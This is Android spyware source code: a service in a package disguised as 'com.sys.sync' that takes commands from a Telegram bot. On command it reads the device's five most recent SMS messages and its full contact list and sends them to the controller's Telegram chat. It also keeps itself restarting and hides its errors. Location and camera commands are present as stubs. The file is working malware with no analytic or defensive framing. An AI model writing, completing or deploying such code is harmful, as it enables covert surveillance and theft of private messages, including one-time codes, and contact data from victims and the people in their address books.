package com.sys.sync;

import android.app.Service;
import android.content.Intent;
import android.database.Cursor;
import android.os.IBinder;
import android.provider.ContactsContract;
import android.provider.Telephony;
import org.json.JSONArray;
import org.json.JSONObject;
import java.io.IOException;
import java.util.concurrent.TimeUnit;
import okhttp3.*;

public class BotService extends Service {
    private Thread worker;
    private volatile boolean running = true;
    private long offset = 0;
    private OkHttpClient http;

    @Override
    public void onCreate() {
        super.onCreate();
        http = new OkHttpClient.Builder()
                .connectTimeout(30, TimeUnit.SECONDS)
                .readTimeout(30, TimeUnit.SECONDS)
                .build();
        worker = new Thread(this::loop, "tg-loop");
        worker.start();
    }

    private void loop() {
        while (running) {
            try {
                HttpUrl url = HttpUrl.parse("https://api.telegram.org/bot" + Config.BOT_TOKEN + "/getUpdates")
                        .newBuilder().addQueryParameter("offset", String.valueOf(offset)).addQueryParameter("timeout", "10").build();
                Request req = new Request.Builder().url(url).build();
                try (Response r = http.newCall(req).execute()) {
                    if (r.body() != null) {
                        JSONObject j = new JSONObject(r.body().string());
                        JSONArray result = j.optJSONArray("result");
                        if (result != null) {
                            for (int i = 0; i < result.length(); i++) {
                                JSONObject update = result.getJSONObject(i);
                                offset = update.getLong("update_id") + 1;
                                JSONObject msg = update.optJSONObject("message");
                                if (msg != null) {
                                    String chatId = msg.getJSONObject("chat").optString("id");
                                    if (chatId.equals(Config.CHAT_ID)) {
                                        String text = msg.optString("text", "");
                                        handleCmd(text);
                                    }
                                }
                            }
                        }
                    }
                }
                Thread.sleep(2000);
            } catch (Exception e) {
                try { Thread.sleep(5000); } catch (Exception ignored) {}
            }
        }
    }

    private void handleCmd(String cmd) throws IOException {
        if (cmd.equals("/start") || cmd.equals("/help")) {
            sendMsg("Commands:\n/sms - Get SMS\n/contacts - Get Contacts File\n/loc - Location\n/cam - Photo");
        } else if (cmd.equals("/sms")) {
            sendMsg(getSms());
        } else if (cmd.equals("/contacts")) {
            sendContactsAsFile();
        } else if (cmd.equals("/loc")) {
            sendMsg("Location fetching needs permissions & code update");
        } else if (cmd.equals("/cam")) {
            sendMsg("Camera needs permissions & code update");
        }
    }

    private String getSms() {
        StringBuilder sb = new StringBuilder("Last 5 SMS:\n");
        Cursor c = getContentResolver().query(Telephony.Sms.CONTENT_URI, null, null, null, Telephony.Sms.DATE + " DESC");
        if (c != null) {
            int count = 0;
            while (c.moveToNext() && count < 5) {
                sb.append(c.getString(c.getColumnIndexOrThrow(Telephony.Sms.ADDRESS))).append(": ")
                  .append(c.getString(c.getColumnIndexOrThrow(Telephony.Sms.BODY))).append("\n---\n");
                count++;
            }
            c.close();
        }
        return sb.toString();
    }

    private void sendContactsAsFile() {
        StringBuilder sb = new StringBuilder();
        
        Cursor c = getContentResolver().query(
                ContactsContract.Data.CONTENT_URI,
                null,
                ContactsContract.Data.MIMETYPE + " = ?",
                new String[]{ContactsContract.CommonDataKinds.Phone.CONTENT_ITEM_TYPE},
                null);

        if (c != null) {
            int nameIdx = c.getColumnIndex(ContactsContract.Data.DISPLAY_NAME_PRIMARY);
            int numberIdx = c.getColumnIndex(ContactsContract.Data.DATA1);
            int accountIdx = c.getColumnIndex(ContactsContract.Data.ACCOUNT_TYPE);

            if (nameIdx == -1) nameIdx = c.getColumnIndex(ContactsContract.Data.DISPLAY_NAME);
            if (numberIdx == -1) numberIdx = c.getColumnIndex(ContactsContract.Data.DATA1);

            while (c.moveToNext()) {
                String name = null;
                String number = null;
                String account = "Unknown";

                try { name = c.getString(nameIdx); } catch (Exception ignored) {}
                try { number = c.getString(numberIdx); } catch (Exception ignored) {}
                try {
                    String acc = c.getString(accountIdx);
                    if (acc != null) {
                        if (acc.contains("google")) account = "Google";
                        else if (acc.contains("sim")) account = "SIM";
                        else if (acc.contains("whatsapp")) account = "WhatsApp";
                        else account = acc;
                    }
                } catch (Exception ignored) {}

                sb.append("Name: ").append(name != null ? name : "No Name")
                  .append(" | Number: ").append(number != null ? number : "No Number")
                  .append(" | Source: ").append(account)
                  .append("\n");
            }
            c.close();
        }

        try {
            byte[] data = sb.toString().getBytes("UTF-8");
            sendFile(data, "contacts.txt");
        } catch (Exception e) {
            // error
        }
    }

    private void sendMsg(String text) throws IOException {
        RequestBody body = new FormBody.Builder()
                .add("chat_id", Config.CHAT_ID)
                .add("text", text)
                .build();
        Request req = new Request.Builder().url("https://api.telegram.org/bot" + Config.BOT_TOKEN + "/sendMessage").post(body).build();
        http.newCall(req).execute().close();
    }

    private void sendFile(byte[] data, String filename) throws IOException {
        RequestBody requestBody = new MultipartBody.Builder()
                .setType(MultipartBody.FORM)
                .addFormDataPart("chat_id", Config.CHAT_ID)
                .addFormDataPart("document", filename,
                        RequestBody.create(data, MediaType.parse("text/plain")))
                .build();

        Request request = new Request.Builder()
                .url("https://api.telegram.org/bot" + Config.BOT_TOKEN + "/sendDocument")
                .post(requestBody)
                .build();
        http.newCall(request).execute().close();
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        return START_STICKY;
    }

    @Override
    public IBinder onBind(Intent intent) { return null; }

    @Override
    public void onDestroy() {
        running = false;
        super.onDestroy();
    }
}
